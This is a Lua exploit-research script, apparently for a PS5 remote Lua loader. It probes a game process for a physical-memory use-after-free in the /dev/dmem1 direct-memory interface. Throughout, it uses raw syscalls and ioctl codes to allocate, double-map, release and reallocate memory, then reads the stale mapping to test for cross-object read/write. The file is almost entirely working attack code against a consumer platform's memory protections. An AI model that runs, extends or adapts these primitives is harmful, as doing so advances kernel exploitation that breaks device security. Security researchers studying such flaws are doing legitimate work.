-- PHYS-UAF experiment (game process, 14.00) — raw syscalls, verified primitives.
-- alloc  = ioctl(/dev/dmem1, 0xC0288011, args40:[0x10]=size [0x18]=align [0x20]=memtype) -> args[0]=directMemStart
-- map    = mmap(0, size, prot, MAP_SHARED|MAP_ALIGNED(14)=0x0E000001, dmem_fd, offset=directMemStart)
-- release= ioctl(/dev/dmem1, 0x80108002, args16:[0]=start [8]=len)
-- Q: does ReleaseDirectMemory tear down the live CPU mapping / relinquish the phys so a later alloc reuses it,
--    while the stale userland PTE still reads/writes it? (phys-UAF -> potential cross-object R/W)
-- Run: python3 /home/matta/.t3/projects/ps5-exploration/remote_lua_loader/payloads/send_lua.py 192.168.48.93 9026 dmem_physuaf.lua
syscall.resolve({ getpid=20, open=5, close=6, ioctl=54, mmap=0x1dd, mmap_dmem=0x274, set_chicken_switches=0x283 })
local function num(x) if type(x)=="number" then return x end return x:tonumber() end
local function errs() if get_error_string then return tostring(get_error_string()) end return "?" end
local function p(...) print(string.format(...)) end
local SIZE=0x4000
local BAD=num(uint64("0xffffffffffffffff"))

local fd
local function alloc(mt)
  local a=memory.alloc(0x40); for i=0,7 do memory.write_qword(a+i*8,0) end
  memory.write_qword(a+0x10,SIZE); memory.write_qword(a+0x18,SIZE); memory.write_dword(a+0x20,mt or 1)
  local r=num(syscall.ioctl(fd,0xC0288011,a))
  return r, memory.read_qword(a)
end
local function mapP(off)
  local r=uint64(syscall.mmap(0, SIZE, 3, 0x0E000001, fd, off))
  return r
end
local function release(off)
  local b=memory.alloc(0x10); memory.write_qword(b,off); memory.write_qword(b+8,SIZE)
  return num(syscall.ioctl(fd,0x80108002,b))
end
local function valid(a) return num(a)~=BAD and num(a)>0 end

function main()
  p("[UAF] pid=%d fw=%s", num(syscall.getpid()), tostring(FW_VERSION))
  num(syscall.set_chicken_switches(1))
  local pbuf=memory.alloc(0x20); memory.write_buffer(pbuf,"/dev/dmem1\0")
  fd=num(syscall.open(pbuf,2)); p("[UAF] dmem1 fd=%d", fd)

  -- alloc P1 + map V1 + marker
  local r,P1=alloc(1); if r~=0 then p("[UAF] alloc1 fail %s",errs()); return end
  local V1=mapP(P1); p("[UAF] P1=%s V1=%s", hex(P1), hex(V1))
  if not valid(V1) then p("[UAF] map1 fail %s",errs()); return end
  local M1=uint64("0x00000000A11CE001"); memory.write_qword(V1,M1)
  p("[UAF] V1 marker match=%s", tostring(num(memory.read_qword(V1))==num(M1)))

  -- double-map same P1 (aliasing) + chicken: does a 2nd VA alias the same phys?
  local V1b=mapP(P1)
  if valid(V1b) then
    p("[UAF] double-map V1b=%s read=%s aliases=%s", hex(V1b), hex(memory.read_qword(V1b)), tostring(num(memory.read_qword(V1b))==num(M1)))
  else p("[UAF] double-map ret err=%s", errs()) end

  -- release P1 while V1 still mapped
  local rr=release(P1); p("[UAF] release(P1) ret=%d err=%s", rr, errs())

  -- NON-faulting: re-alloc, does it return the same phys P1 (reuse)?
  local r2,P2=alloc(1); p("[UAF] realloc P2=%s reuse_of_P1=%s", hex(P2), tostring(num(P2)==num(P1)))
  local V2
  if r2==0 and num(P2)==num(P1) then
    V2=mapP(P2)
    if valid(V2) then
      local M3=uint64("0x00000000DEADBEEF"); memory.write_qword(V2,M3)
      p("[UAF] wrote M3 via fresh V2=%s", hex(V2))
    end
  end

  -- LAST (may fault): read V1 after release. If PTE torn down -> fault. If stale -> reads M1 or (if reused) M3.
  p("[UAF] LAST: reading V1 after release (if this is final line => PTE torn down -> fault)")
  local post=memory.read_qword(V1)
  p("[UAF] V1 after release=%s  (==M3 DEADBEEF => STALE-PTE PHYS-UAF; ==M1 => mapping kept but phys not reused; 0 => cleared)", hex(post))
  p("[UAF] DONE no-fault  verdict: stale_uaf=%s", tostring(num(post)==0xDEADBEEF))
end
main()
